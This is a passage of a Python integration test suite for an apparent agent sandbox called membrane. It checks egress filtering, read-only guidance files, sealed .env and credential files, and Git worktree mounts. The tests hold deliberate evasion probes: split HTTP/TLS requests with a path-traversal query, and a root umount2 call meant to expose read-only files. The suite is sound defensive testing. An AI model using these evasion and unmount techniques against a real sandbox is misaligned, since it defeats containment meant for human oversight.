                    sock.sendall(data)
            while True:
                try:
                    tls.do_handshake()
                    flush()
                    break
                except ssl.SSLWantReadError:
                    flush()
                    incoming.write(sock.recv(65536))
            def send(data):
                tls.write(data)
                flush()
            def recv():
                while True:
                    try:
                        return tls.read(65536)
                    except ssl.SSLWantReadError:
                        flush()
                        data = sock.recv(65536)
                        if not data:
                            return b''
                        incoming.write(data)
        else:
            send, recv = sock.sendall, lambda: sock.recv(65536)
        request = (method + ' /anything/private?x=/../../public HTTP/1.1\r\n'
                   'Host: httpbin.org\r\nConnection: close\r\n\r\n').encode()
        send(request[:1])
        time.sleep(0.2)
        send(request[1:])
        response = b''
        while b'\r\n' not in response:
            chunk = recv()
            assert chunk, response
            response += chunk
        assert response.split(b' ')[1] == expected, response
        print('PASS', 'TLS' if secure else 'HTTP', method)
'''])
    check(ctx, result.stdout.count('PASS') == 3, '35 fragmented HTTP/TLS denies and allowed GET')


def group_36(ctx):
    # Instruction composition must use a session snapshot and preserve all host
    # originals, including independently customized Codex and Claude guidance.
    home = ctx.workdir / "host-home"
    state = home / ".membrane"
    env = isolated_home(ctx, home)
    membrane(ctx, ["true"], env=env)
    check(ctx, (state / "config.yaml").read_bytes() == (REPO_ROOT / "config.yaml").read_bytes()
          and not (state / "home").exists() and not (state / "AGENTS.md").exists(),
          "configuration initialized without creating legacy home or guidance")
    template = state / "agent-root"
    check(ctx, all((template / name).read_bytes() == (REPO_ROOT / "AGENTS.md").read_bytes()
                   and not (template / name).is_symlink()
                   for name in ("etc/membrane/AGENTS.md", "etc/claude-code/CLAUDE.md")),
          "agent-root guidance defaults initialized at explicit destinations")
    global_yaml = "# User policy\nallow: [192.0.2.0/24]\ndeny: [192.0.2.128/25]\nargs: [-e, VISIBLE_LITERAL=fixture]\n"
    (state / "config.yaml").write_text(global_yaml)
    config(ctx, "allow: [198.51.100.0/24]\nreadonly: [.membrane.yaml]\n")
    project = {name: "project " + name + "\n" for name in ("AGENTS.md", "CLAUDE.md", "CLAUDE.local.md")}
    for name, content in project.items():
        (ctx.workdir / name).write_text(content)
    codex = template / "home/agent/.codex"
    codex.mkdir(parents=True)
    canonical = template / "etc/membrane/AGENTS.md"
    claude = template / "etc/claude-code/CLAUDE.md"
    base = "Existing Codex instructions.\n"
    (codex / "AGENTS.md").write_text(base)
    shipped = (REPO_ROOT / "AGENTS.md").read_text()
    for number, (override, skip) in enumerate(((None, False), ("User override.\n", False), (" \n", True))):
        if number == 1:
            for source in (state / "config.yaml", canonical, claude):
                source.rename(source.with_name(source.name + ".user"))
                source.symlink_to(source.name + ".user")
        guidance = shipped + f"\nUser guidance revision {number}\n"
        canonical.write_text(guidance)
        claude_guidance = f"Independent Claude guidance {number}\n"
        claude.write_text(claude_guidance)
        if override is not None:
            (codex / "AGENTS.override.md").write_text(override)
        active = "AGENTS.override.md" if override and override.strip() else "AGENTS.md"
        original = override if active == "AGENTS.override.md" else base
        result = membrane(ctx, ["python3", "-c", r"""import errno, json, sys
from pathlib import Path
active, original, guidance, claude_guidance, global_yaml, skip, project = sys.argv[1:]
canonical = Path('/etc/membrane/AGENTS.md')
claude = Path('/etc/claude-code/CLAUDE.md')
codex = Path('/home/agent/.codex') / active
assert canonical.read_text() == guidance
assert claude.read_text() == claude_guidance
assert codex.read_text() == original + '\n\n' + guidance
files = [canonical, claude, codex]
global_file = Path('/etc/membrane/config.yaml')
if skip == 'true':
    assert not global_file.exists()
else:
    assert global_file.read_text() == global_yaml
    files.append(global_file)
for name in ('effective-policy.json', 'effective-policy.yaml', 'global-policy.yaml'):
    assert not (Path('/etc/membrane') / name).exists()
for filename, content in json.loads(project).items():
    assert Path(filename).read_text() == content
assert Path('.membrane.yaml').is_file()
for file in files:
    try:
        with file.open('a'):
            pass
    except OSError as error:
        assert error.errno == errno.EROFS, (file, error)
    else:
        raise AssertionError(str(file) + ' is writable')
print('editable-instructions-ok')
""", active, original, guidance, claude_guidance, global_yaml, str(skip).lower(), json.dumps(project)], env=env,
            options=["--no-global-config=" + str(skip).lower(), "--allow=203.0.113.0/24"])
        check(ctx, "editable-instructions-ok" in result.stdout,
              f"revision {number}: latest guidance, readonly files, Codex {active}, skip global={skip}")
        check(ctx, (codex / "AGENTS.md").read_text() == base and
              (override is None or (codex / "AGENTS.override.md").read_text() == override),
              "template Codex originals unchanged")
        check(ctx, all((ctx.workdir / name).read_text() == content for name, content in project.items()),
              "project instructions unchanged")
        check(ctx, (state / "config.yaml").read_text() == global_yaml and
              canonical.read_text() == guidance and claude.read_text() == claude_guidance and
              (number == 0 or all(os.readlink(source) == source.name + ".user"
                                 for source in (state / "config.yaml", canonical, claude))),
              "user edits and symlinks preserved on subsequent starts")
        check(ctx, not list((state / "sessions").glob("*/runtime")), "session copies cleaned up")

    # Readonly imported directories must retain modes without stranding runtime
    # cleanup. Later template edits cannot change a staged or running session.
    private = template / "home/agent/readonly-fixture"
    private.mkdir()
    original = private / "membrane-template-fixture"
    original.write_text("first")
    private.chmod(0o555)
    try:
        for revision in ("first", "later"):
            directory = ctx.workdir / ("prepared-" + revision)
            directory.mkdir()
            command = ["python3", "-c", """from pathlib import Path
import time
import sys
file = Path('/home/agent/readonly-fixture/membrane-template-fixture')
assert file.read_text() == sys.argv[1]
assert file.parent.stat().st_mode & 0o777 == 0o555
Path('ready').touch()
while not Path('continue').exists():
    time.sleep(.02)
assert file.read_text() == sys.argv[1]
file.write_text('private workload edit')
""", revision]
            with Session(ctx, directory, command, env=env) as session:
                session.wait_for("ready")
                runtime = state / "sessions" / session.id / "runtime"
                prepared = runtime / "agent-root/home/agent/readonly-fixture/membrane-template-fixture"
                check(ctx, prepared.read_text() == revision and prepared.parent.stat().st_mode & 0o777 == 0o555,
                      revision + ": private staged contents and readonly directory mode")
                original.write_text("later")
                check(ctx, prepared.read_text() == revision, "template edit does not alter prepared input")
                prepared.write_text("session edit")
                check(ctx, original.read_text() == "later", "staged edit does not alter template")
                session.release()
                session.wait()
                check(ctx, original.read_text() == "later" and not runtime.exists(),
                      "private writes leave template unchanged; readonly staging cleaned up")
                cleaned(ctx, session)
    finally:
        private.chmod(0o755)

    # A malformed source must fail before any workload command can run.
    broken = template / "broken-import"
    broken.symlink_to("missing-import-target")
    try:
        result = membrane(ctx, ["touch", "invalid-template-workload"], env=env, expected=1)
        check(ctx, str(broken) in result.stderr and not (ctx.workdir / "invalid-template-workload").exists(),
              "invalid template rejected before workload execution")
        check(ctx, not list((state / "sessions").glob("*/runtime")), "failed preparation cleaned up")
    finally:
        broken.unlink()


def group_37(ctx):
    base = ctx.workdir.resolve()
    workspace = base / 'primary workspace'
    shared = base / 'shared library'
    readonly = base / 'readonly directory'
    empty = base / 'empty readonly'
    global_dir = base / 'global library'
    unselected = base / 'unselected'
    for directory in (workspace, shared, readonly, empty, global_dir, unselected):
        directory.mkdir()
    (base / 'parent-only').write_text('outside\n')
    (unselected / 'file').write_text('outside\n')
    (base / 'shared link').symlink_to(shared, target_is_directory=True)
    (shared / 'outside').symlink_to(unselected, target_is_directory=True)
    for root in (workspace, shared, global_dir):
        for name in ('.env', 'nested/.env', 'secrets/credentials.json', 'nested/secrets/credentials.json',
                     'nested/mysecrets/credentials.json', 'unrelated', 'workspace-readonly',
                     'global-only', 'global-readonly', 'global-anchor'):
            path = root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text('fixture data\n')
    (shared / '.membrane.yaml').write_text(json.dumps({
        'sealed': ['*'], 'mounts': [{'path': str(unselected)}]}))
    (shared / 'linked tree').mkdir()
    (shared / 'linked tree/child').write_text('symlink target\n')
    (shared / 'linked tree/back').symlink_to('.', target_is_directory=True)
    (workspace / 'selected-link').symlink_to(shared / 'linked tree', target_is_directory=True)
    (workspace / 'shared-alias').symlink_to(shared, target_is_directory=True)
    (shared / 'sealed-dangling').symlink_to('missing-target')
    (shared / 'parent-target').write_text('parent anchored\n')
    (shared / 'absolute-target.txt').write_text('absolute anchored\n')
    (shared / 'only-alias').write_text('not traversed via alias\n')
    (readonly / '.env').write_text('sealed over readonly baseline\n')
    (readonly / 'file').write_text('readonly\n')
    copy_policy_workload(workspace)
    policy_home = base / 'policy-home'
    env = isolated_home(ctx, policy_home)
    (policy_home / '.membrane/config.yaml').write_text(
        "mounts: [{path: '../global library'}, {path: '../shared library'}]\n"
        "sealed: [global-only, './global-anchor']\nreadonly: [global-readonly, .env]\n")
    # JSON is YAML; quoting preserves absolute paths and spaces on both hosts.
    mounts = [{'path': '../shared link'}, {'path': str(shared), 'mode': 'rw'},
              {'path': str(readonly), 'mode': 'ro'}, {'path': '../empty readonly', 'mode': 'ro'},
              {'path': '.', 'mode': 'rw'}]
    (workspace / '.membrane.yaml').write_text(json.dumps({
        'mounts': mounts, 'sealed': ['.env', 'secrets/credentials.json', 'selected-link', 'sealed-dangling'],
        'readonly': ['workspace-readonly']}))
    command = ['sudo', 'python3', '-c', '''import os, runpy, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
workspace, shared, readonly, empty, global_dir = map(Path, sys.argv[1:6])
assert Path.cwd() == workspace
assert not (workspace.parent / 'parent-only').exists()
assert not (workspace.parent / 'unselected').exists()
assert not (workspace.parent / 'shared link').exists()
assert not (shared / 'outside/file').exists()
assert global_dir.exists() == (sys.argv[6] == 'false')
for root in [workspace, shared, readonly, empty] + ([global_dir] if global_dir.exists() else []):
    p['check'](bool(os.statvfs(root).f_flag & os.ST_RDONLY) == (root in (readonly, empty)),
               'kernel mount mode: ' + str(root))
if global_dir.exists(): (global_dir / 'written').write_text('global writeback')
for root in [workspace, shared] + ([global_dir] if global_dir.exists() else []):
    for name in ('.env', 'nested/.env', 'secrets/credentials.json', 'nested/secrets/credentials.json'):
        path = root / name
        p['denied']('unanchored selector: ' + str(path), path.read_bytes)
    for name in ('unrelated', 'nested/mysecrets/credentials.json'):
        (root / name).write_text('ordinary writeback')
    assert (root / 'workspace-readonly').read_bytes()
    p['denied']('workspace readonly across roots', lambda: (root / 'workspace-readonly').write_text('bad'))
    if sys.argv[6] == 'false':
        p['denied']('global sealed across roots', (root / 'global-only').read_bytes)
        assert (root / 'global-readonly').read_bytes()
        p['denied']('global readonly across roots', lambda: (root / 'global-readonly').write_text('bad'))
    else:
        (root / 'global-only').write_text('global skipped')
        (root / 'global-readonly').write_text('global skipped')
if sys.argv[6] == 'false':
    p['denied']('global relative anchor uses primary workspace', (workspace / 'global-anchor').read_bytes)
else:
    (workspace / 'global-anchor').write_text('global skipped')
(shared / 'global-anchor').write_text('anchor excludes additional root')
p['denied']('sealed beats readonly mount baseline', (readonly / '.env').read_bytes)
p['denied']('protected link into selected root', (workspace / 'selected-link/child').read_bytes)
p['denied']('resolved selected target', (shared / 'linked tree/child').read_bytes)
p['denied']('protected symlink itself', (workspace / 'selected-link').unlink)
p['denied']('dangling protected symlink', (shared / 'sealed-dangling').unlink)
p['denied']('alias cannot clear selected target policy', (workspace / 'shared-alias/.env').read_bytes)
(shared / 'written').write_text('additional writeback')
(workspace / 'written').write_text('primary writeback')
p['access'](readonly / 'file', False, readonly_mount=True)
p['denied']('readonly child creation', lambda: (readonly / 'new').touch(), readonly_mount=True)
p['denied']('empty readonly root creation', lambda: (empty / 'new').touch(), readonly_mount=True)
p['gate']()
''', str(workspace), str(shared), str(readonly), str(empty), str(global_dir)]
    for skip in (False, True):
        # Check HOME before sudo, which may choose root's HOME.
        probe = ['bash', '-c', 'test "$HOME" = /home/agent && exec "$@"', 'mount-check',
                 *command, str(skip).lower()]
        with Session(ctx, workspace, probe, env=env,
                     options=['--no-global-config=' + str(skip).lower()]) as session:
            session.wait_for('ready')
            agent = inspect(ctx, 'membrane-agent-' + session.id)
            expected = {str(p) for p in (workspace, shared, readonly, empty)}
            if not skip:
                expected.add(str(global_dir))
            selected = [m for m in agent['Mounts'] if m['Source'] in expected]
            check(ctx, len(selected) == len(expected)
                  and all(m['Source'] == m['Destination'] for m in selected)
                  and agent['Config']['WorkingDir'] == str(workspace),
                  f'37 skip global={skip}: canonical mounts, deduplication and primary working directory')
            check(ctx, all(m['RW'] == (m['Source'] not in (str(readonly), str(empty))) for m in selected),
                  '37 Docker mount flags honor ro/rw modes')
            handler = inspect(ctx, 'membrane-handler-' + session.id)
            roots = [m for m in handler['Mounts'] if m['Destination'].startswith('/policy-roots/')]
            # Desktop reports the native handler's bind sources in VM paths.
            sources = {m['Source'] for m in roots}
            if sys.platform == 'darwin':
                sources = {path.removeprefix('/host_mnt') for path in sources}
            check(ctx, len(roots) == len(expected) and sources == expected
                  and all(m['Type'] == 'bind' and not m['RW'] for m in roots),
                  'handler gets only selected roots needed for enrollment')
            session.release()
            output = session.wait()
            ctx.output.extend(line for line in output.splitlines() if line.startswith('PASS '))
            cleaned(ctx, session)
        for name in ('ready', 'continue'):
            (workspace / name).unlink()
        check(ctx, (shared / 'written').read_text() == 'additional writeback'
              and (workspace / 'written').read_text() == 'primary writeback', '37 rw host writeback')
    check(ctx, (global_dir / 'written').read_text() == 'global writeback', '37 relative global mount writeback')
    # Anchors select locations without adding mounts or following directory aliases.
    (workspace / '.membrane.yaml').write_text(json.dumps({
        'mounts': mounts,
        'sealed': ['./.env', './secrets/credentials.json', '../shared library/nested/../parent-target',
                   str(shared / 'nested/../absolute-*.txt'), '../unselected/file', str(unselected / 'file'),
                   './shared-alias/only-alias', './missing']}))
    result = membrane(ctx, ['sudo', 'python3', '-c', """import runpy, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
workspace, shared = map(Path, sys.argv[1:])
for root in (workspace, shared):
    for name in ('.env', 'nested/.env', 'secrets/credentials.json', 'nested/secrets/credentials.json'):
        path = root / name
        if root == workspace and name in ('.env', 'secrets/credentials.json'):
            p['denied']('primary anchored selector: ' + name, path.read_bytes)
        else:
            assert path.read_bytes()
            path.write_text('outside primary anchor')
for name in ('parent-target', 'absolute-target.txt'):
    p['denied']('additional anchored selector: ' + name, (shared / name).read_bytes)
assert (workspace / 'shared-alias/only-alias').read_bytes()
(shared / 'only-alias').write_text('directory alias is not a traversal root')
assert not (workspace.parent / 'unselected').exists()
assert not (shared / 'outside/file').exists()
assert not (workspace / 'missing').exists()
print('PASS anchors, component boundaries and selected-tree containment', flush=True)
""", str(workspace), str(shared)], cwd=workspace, env=env)
    ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
    (workspace / '.membrane.yaml').write_text(json.dumps({
        'mounts': mounts, 'sealed': ['../shared library/outside']}))
    result = membrane(ctx, ['echo', 'workload-started'], cwd=workspace, env=env, expected=None)
    check(ctx, result.returncode != 0 and 'must resolve within a selected directory' in result.stderr
          and 'workload-started' not in result.stdout, '37 protected symlink escape rejected before startup')
    # Equal-path conflicts must reach both bind and inode enforcement. Select
    # the existing symlink targets so the escape check above is independent.
    for entries, readonly_root in (
        ([{'path': '.', 'mode': 'ro'}], workspace),
        ([{'path': '../shared link', 'mode': 'ro'}, {'path': str(shared), 'mode': 'rw'}], shared),
    ):
        (workspace / '.membrane.yaml').write_text(json.dumps({
            'mounts': entries + [{'path': str(shared)}, {'path': str(unselected)}]}))
        result = membrane(ctx, ['sudo', 'python3', '-c', '''import os, runpy, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
readonly = Path(sys.argv[1])
assert os.statvfs(readonly).f_flag & os.ST_RDONLY
p['access'](readonly / 'unrelated', False, readonly_mount=True)
p['denied']('merged readonly root creation', lambda: (readonly / 'new').touch(), readonly_mount=True)
if readonly != Path.cwd():
    Path('written').write_text('primary remains writable')
''', str(readonly_root)], cwd=workspace, env=env)
        ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
        check(ctx, result.stderr.count('membrane: warning: conflicting mount modes') == 1
              and f'conflicting mount modes for {json.dumps(str(readonly_root))}' in result.stderr
              and 'using ro' in result.stderr,
              '37 equal-path conflict resolves readonly with one warning: ' + readonly_root.name)
    for entries, message in (
        ([{'path': '../shared library', 'mode': 'invalid'}], 'must be ro or rw'),
        ([{'path': '../missing'}], 'no such file'),
        ([{'path': '../parent-only'}], 'not a directory'),
    ):
        (workspace / '.membrane.yaml').write_text(json.dumps({'mounts': entries}))
        result = membrane(ctx, ['echo', 'workload-started'], cwd=workspace, env=env, expected=None)
        check(ctx, result.returncode != 0 and message in result.stderr and 'workload-started' not in result.stdout,
              '37 invalid mount fails before workload: ' + message)
    check(ctx, not (base / 'missing').exists(), '37 missing source was not created')


def group_38(ctx):
    repo = (ctx.workdir / 'main repo').resolve()
    repo.mkdir()
    # Host-only fixture setup must not run personal hooks or require signing.
    # Command-local options leave the agent's Git operations below unchanged.
    git = ['git', '-c', 'core.hooksPath=/dev/null', '-c', 'commit.gpgSign=false']
    run(ctx, [*git, 'init', str(repo)])
    (repo / 'tracked').write_text('original\n')
    run(ctx, [*git, '-C', str(repo), 'add', 'tracked'])
    run(ctx, [*git, '-C', str(repo), '-c', 'user.name=Membrane Test', '-c',
              'user.email=membrane@example.invalid', 'commit', '-m', 'fixture'])
    workspace = repo / '.worktrees/fix'
    sibling = repo / '.worktrees/sibling'
    run(ctx, [*git, '-C', str(repo), 'worktree', 'add', '-b', 'fix', str(workspace)])
    run(ctx, [*git, '-C', str(repo), 'worktree', 'add', '-b', 'sibling', str(sibling)])
    external = ctx.workdir.resolve() / 'external worktree'
    unselected = ctx.workdir.resolve() / 'unselected worktree'
    run(ctx, [*git, '-C', str(repo), 'worktree', 'add', '-b', 'external', str(external)])
    run(ctx, [*git, '-C', str(repo), 'worktree', 'add', '--detach', str(unselected)])
    (repo / '.membrane.yaml').write_text(json.dumps({
        'sealed': ['*'], 'mounts': [{'path': str(unselected)}]}))
    for directory in ('readonly/rw', 'sealed/rw', 'rw/ro', 'rw/ro-sibling'):
        (workspace / directory).mkdir(parents=True)
        (workspace / directory / 'file').write_text('fixture\n')
    # A host read-only bind can survive guest unmount. The same inode
    # reached through its writable parent must independently deny writes.
    os.link(workspace / 'rw/ro/file', workspace / 'rw/ro-alias')
    # Unanchored selectors also match outside the primary worktree.
    (repo / 'sealed').write_text('additional sealed file\n')
    (repo / 'readonly/rw').mkdir(parents=True)
    (repo / 'readonly/rw/file').write_text('inherited additional readonly\n')
    (repo / 'worktree-alias').symlink_to('.worktrees/fix', target_is_directory=True)
    copy_policy_workload(workspace)
    mounts = [{'type': 'git-root', 'mode': 'ro'}, {'path': '.', 'mode': 'rw'},
              {'path': 'readonly/rw', 'mode': 'rw'}, {'path': 'sealed/rw', 'mode': 'rw'},
              {'path': 'rw', 'mode': 'rw'}, {'path': 'rw/ro', 'mode': 'ro'},
              {'path': str(repo / 'readonly/rw'), 'mode': 'rw'}]
    for reverse in (False, True):
        (workspace / '.membrane.yaml').write_text(json.dumps({
            'mounts': list(reversed(mounts)) if reverse else mounts,
            'readonly': ['readonly/', 'sealed/'], 'sealed': ['sealed/']}))
        command = ['sudo', 'python3', '-c', '''import ctypes, errno, os, runpy, subprocess, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
repo = Path(sys.argv[1])
assert str(Path.cwd()) == sys.argv[2]
for path, readonly in ((repo, True), (Path.cwd(), False), (Path('rw'), False),
                       (Path('rw/ro'), True), (Path('readonly/rw'), False),
                       (Path('sealed/rw'), False), (repo / 'readonly/rw', False)):
    p['check'](bool(os.statvfs(path).f_flag & os.ST_RDONLY) == readonly, 'kernel mount mode: ' + str(path))
assert subprocess.check_output(['git', 'log', '-1', '--format=%s'], text=True).strip() == 'fixture'
Path('tracked').write_text('edited\\n')
Path('created').write_text('new file\\n')
assert '+edited' in subprocess.check_output(['git', 'diff', '--', 'tracked'], text=True)
Path('rw/ordinary').write_text('ordinary\\n')
Path('rw/ro-sibling/file').write_text('prefix sibling writable\\n')
p['access'](repo / 'sealed', True, readonly_mount=True)
p['access'](repo / 'readonly/rw/file', False)
p['access'](repo / 'tracked', False, readonly_mount=True)
p['access'](repo / '.worktrees/sibling/tracked', False, readonly_mount=True)
p['denied']('readonly repo root', lambda: (repo / 'new').touch(), readonly_mount=True)
p['denied']('readonly child', lambda: Path('rw/ro/new').touch(), readonly_mount=True)
p['access']('rw/ro/file', False, readonly_mount=True)
p['access']('readonly/rw/file', False)
p['access']('sealed/rw/file', True)
p['access'](repo / 'worktree-alias/readonly/rw/file', False)
p['access'](repo / 'worktree-alias/sealed/rw/file', True)
(repo / 'worktree-alias/tracked').write_text('edited through ancestor alias\\n')
for args in (['add', 'tracked'], ['update-ref', 'refs/heads/must-not-exist', 'HEAD']):
    result = subprocess.run(['git', *args], text=True, capture_output=True)
    assert result.returncode != 0 and any(message in result.stderr for message in
                                        ('Permission denied', 'Read-only file system')), result
print('PASS linked-worktree history, diff and edits; metadata writes denied', flush=True)
p['gate']()
# Removing this bind exposes the same inodes through the writable parent.
child = Path('rw/ro').resolve()
mount_path = str(child)
for char in (chr(92), chr(9), chr(10), ' '):
    mount_path = mount_path.replace(char, chr(92) + format(ord(char), '03o'))
mountinfo = Path('/proc/self/mountinfo')
mounts = {line for line in mountinfo.read_text().splitlines() if line.split()[4] == mount_path}
assert mounts, 'unmount target is not a mount point: ' + str(child)
before = (child / 'file').stat()
libc = ctypes.CDLL(None, use_errno=True)
if libc.umount2(os.fsencode(child), 0) != 0:
    error = ctypes.get_errno()
    # Linux also returns EINVAL for a locked mount, not just an invalid target.
    assert error in (errno.EPERM, errno.EACCES, errno.EINVAL), os.strerror(error)
    assert mounts.issubset(mountinfo.read_text().splitlines()), 'mount changed after failed unmount'
    assert os.statvfs(child).f_flag & os.ST_RDONLY
    print('SKIP runtime denied readonly child unmount: ' + errno.errorcode[error]
          + '; eBPF after removal not exercised', flush=True)
else:
    assert not os.statvfs(child).f_flag & os.ST_RDONLY
    # Look up the hardlink through the writable parent first. A lookup
    # through the host's read-only child bind can cache a read-only handle
    # for both names and mask the EACCES check with EROFS.
    Path('rw/after-unmount').write_text('writable parent\\n')
    p['access']('rw/ro-alias', False)
    # runsc assigns separate device IDs to the child and parent binds.
    # Check the inode here and the full backing identity from the host.
    after = (child / 'file').stat()
    assert before.st_ino == after.st_ino, (before, after)
    assert os.path.samefile(child / 'file', 'rw/ro-alias')
    p['access'](child / 'file', False, readonly_mount=True)
    p['denied']('exposed readonly directory child creation', lambda: (child / 'new').touch(), readonly_mount=True)
    print('PASS guest bind removed, protected inode denied through writable parent', flush=True)
''', str(repo), str(workspace)]
        protected = workspace / 'rw/ro/file'
        original = protected.stat()
        with Session(ctx, workspace, command) as session:
            session.wait_for('ready')
            agent = inspect(ctx, 'membrane-agent-' + session.id)
            expected = {str(workspace): True, str(repo): False}
            expected.update({str((workspace / entry['path']).resolve()): entry['mode'] == 'rw'
                             for entry in mounts if 'path' in entry})
            selected = [m for m in agent['Mounts'] if m['Source'] in expected]
            check(ctx, len(selected) == len(expected)
                  and all(m['Source'] == m['Destination'] and m['RW'] == expected[m['Source']] for m in selected),
                  f'38 reverse={reverse}: Docker mount flags honor both overlap directions')
            check(ctx, os.path.samestat(original, protected.stat()) and protected.read_bytes() == b'fixture\n',
                  '38 protected host file intact before child unmount')
            session.release()
            output = session.wait()
            ctx.output.extend(line for line in output.splitlines() if line.startswith(('PASS ', 'SKIP ')))
        check(ctx, os.path.samestat(original, protected.stat()) and protected.read_bytes() == b'fixture\n'
              and original.st_ctime_ns == protected.stat().st_ctime_ns and not (protected.parent / 'new').exists(),
              '38 protected host file and directory intact after teardown')
        for name in ('ready', 'continue'):
            (workspace / name).unlink()
        check(ctx, (workspace / 'tracked').read_text() == 'edited through ancestor alias\n'
              and (workspace / 'created').read_text() == 'new file\n'
              and (sibling / 'tracked').read_text() == 'original\n',
              f'38 reverse={reverse}: both overlap directions, inherited selectors and linked worktree')

    # The main repository need not be an ancestor of the starting worktree.
    copy_policy_workload(external)
    (external / '.membrane.yaml').write_text(json.dumps({
        'mounts': [{'type': 'git-root', 'mode': 'rw'}, {'path': str(repo), 'mode': 'rw'}],
        'sealed': ['sealed/'], 'readonly': ['readonly/']}))
    result = membrane(ctx, ['sudo', 'python3', '-c', '''import os, runpy, subprocess, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
repo, workspace, unselected = map(Path, sys.argv[1:])
assert Path.cwd() == workspace
assert not os.statvfs(repo).f_flag & os.ST_RDONLY
assert not os.statvfs(workspace).f_flag & os.ST_RDONLY
assert not unselected.exists()
assert subprocess.check_output(['git', 'log', '-1', '--format=%s'], text=True).strip() == 'fixture'
Path('tracked').write_text('external edit\\n')
assert '+external edit' in subprocess.check_output(['git', 'diff', '--', 'tracked'], text=True)
(repo / 'tracked').write_text('main repository writeback\\n')
p['access'](repo / 'sealed', True)
p['access'](repo / 'readonly/rw/file', False)
print('PASS external worktree discovers writable main repo; selectors and mount scope preserved', flush=True)
''', str(repo), str(external), str(unselected)], cwd=external)
    ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
    check(ctx, (repo / 'tracked').read_text() == 'main repository writeback\n'
          and (external / 'tracked').read_text() == 'external edit\n', '38 typed rw mount host writeback')

    # Repeated equal-path Git requests must make the workspace readonly,
    # including through a launch symlink, while preserving explicit selectors.
    link = ctx.workdir / 'repo alias'
    link.symlink_to(repo, target_is_directory=True)
    copy_policy_workload(repo)
    (repo / 'ordinary').write_text('primary workspace readonly fixture')
    (Path(ctx.environment['HOME']) / '.membrane/config.yaml').write_text(
        'mounts: [{type: git-root, mode: ro}]\n')
    (repo / '.membrane.yaml').write_text(json.dumps({
        'mounts': [{'type': 'git-root'}, {'type': 'git-root', 'mode': 'ro'}, {'path': str(repo)}],
        'sealed': ['sealed/'], 'readonly': ['readonly/']}))
    for launch in (repo, link):
        result = membrane(ctx, ['sudo', 'python3', '-c', '''import os, runpy, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
assert str(Path.cwd()) == sys.argv[1]
assert os.statvfs('.').f_flag & os.ST_RDONLY
p['access']('ordinary', False, readonly_mount=True)
p['denied']('readonly workspace creation', lambda: Path('new').touch(), readonly_mount=True)
p['access']('sealed', True, readonly_mount=True)
p['access']('readonly/rw/file', False, readonly_mount=True)
''', str(repo)], cwd=launch, env=dict(ctx.environment, PWD=str(launch)),
            options=['--no-global-config=false'])
        ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
        check(ctx, (repo / 'ordinary').read_text() == 'primary workspace readonly fixture'
              and result.stderr.count('membrane: warning: conflicting mount modes') == 1
              and f'conflicting mount modes for {json.dumps(str(repo))}' in result.stderr
              and 'primary workspace: rw' in result.stderr and 'using ro' in result.stderr,
              f'38 {launch.name}: repeated same-root Git mounts resolve readonly and preserve selectors')
    # Explicit/discovered conflicts must merge regardless of whether the
    # canonical repository is the workspace or an additional mount.
    for directory, entries in (
        (repo, [{'type': 'git-root', 'mode': 'ro'}, {'path': str(link), 'mode': 'ro'}]),
        (external, [{'type': 'git-root', 'mode': 'ro'}, {'path': str(repo), 'mode': 'rw'}]),
    ):
        (directory / '.membrane.yaml').write_text(json.dumps({'mounts': entries}))
        result = membrane(ctx, ['sudo', 'python3', '-c', '''import os, runpy, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
repo = Path(sys.argv[1])
assert os.statvfs(repo).f_flag & os.ST_RDONLY
assert bool(os.statvfs('.').f_flag & os.ST_RDONLY) == (Path.cwd() == repo)
p['access'](repo / 'tracked', False, readonly_mount=True)
if Path.cwd() != repo:
    Path('tracked').write_text('workspace remains writable')
''', str(repo)], cwd=directory)
        ctx.output.extend(line for line in result.stdout.splitlines() if line.startswith('PASS '))
        check(ctx, result.stderr.count('membrane: warning: conflicting mount modes') == 1
              and f'conflicting mount modes for {json.dumps(str(repo))}' in result.stderr
              and 'using ro' in result.stderr,
              '38 explicit/discovered conflict resolves readonly: ' + directory.name)
    # Metadata-only discovery must keep sources editable without exposing other
    # checkouts. Check actual Git writes and inspect for duplicate binds.
    metadata = repo / '.git'
    # Reuse the main-checkout launch alias to check canonical discovery too.
    for directory, launch, mode in ((repo, link, 'ro'), (workspace, workspace, 'ro'), (external, external, 'rw')):
        (directory / '.membrane.yaml').write_text(json.dumps({
            'mounts': [{'type': 'git-meta', 'mode': mode}]}))
        # Challenge readonly mounts as root. Writable Git operations must run
        # as the agent so the host can remove newly created object directories.
        prefix = ['sudo'] if mode == 'ro' else []
        command = [*prefix, 'python3', '-c', '''import os, runpy, subprocess, sys
from pathlib import Path
p = runpy.run_path('policy-workload.py')
repo, metadata, sibling, workspace = map(Path, sys.argv[1:5])
readonly = sys.argv[5] == 'ro'
assert Path.cwd() == workspace
assert not os.statvfs('.').f_flag & os.ST_RDONLY
assert bool(os.statvfs(metadata).f_flag & os.ST_RDONLY) == readonly
assert (metadata / 'worktrees/sibling/HEAD').read_text()
if workspace != repo:
    for source in (repo / 'tracked', sibling / 'tracked'):
        assert not source.exists(), 'unselected checkout exposed: ' + str(source)
assert subprocess.check_output(['git', 'log', '-1', '--format=%s'], text=True).strip() == 'fixture'
Path('tracked').write_text('metadata-only edit\\n')
assert '+metadata-only edit' in subprocess.check_output(['git', 'diff', '--', 'tracked'], text=True)
for args in (['add', 'tracked'], ['update-ref', 'refs/heads/git-meta-write', 'HEAD']):
    result = subprocess.run(['git', *args], text=True, capture_output=True)
    if readonly:
        assert result.returncode != 0 and any(message in result.stderr for message in
                                            ('Permission denied', 'Read-only file system')), result
    else:
        assert result.returncode == 0, result
if readonly:
    p['access'](metadata / 'HEAD', False, readonly_mount=True)
    p['denied']('readonly metadata child creation', lambda: (metadata / 'new').touch(), readonly_mount=True)
else:
    assert '+metadata-only edit' in subprocess.check_output(['git', 'diff', '--cached', '--', 'tracked'], text=True)
    assert subprocess.check_output(['git', 'rev-parse', 'refs/heads/git-meta-write']) == subprocess.check_output(['git', 'rev-parse', 'HEAD'])
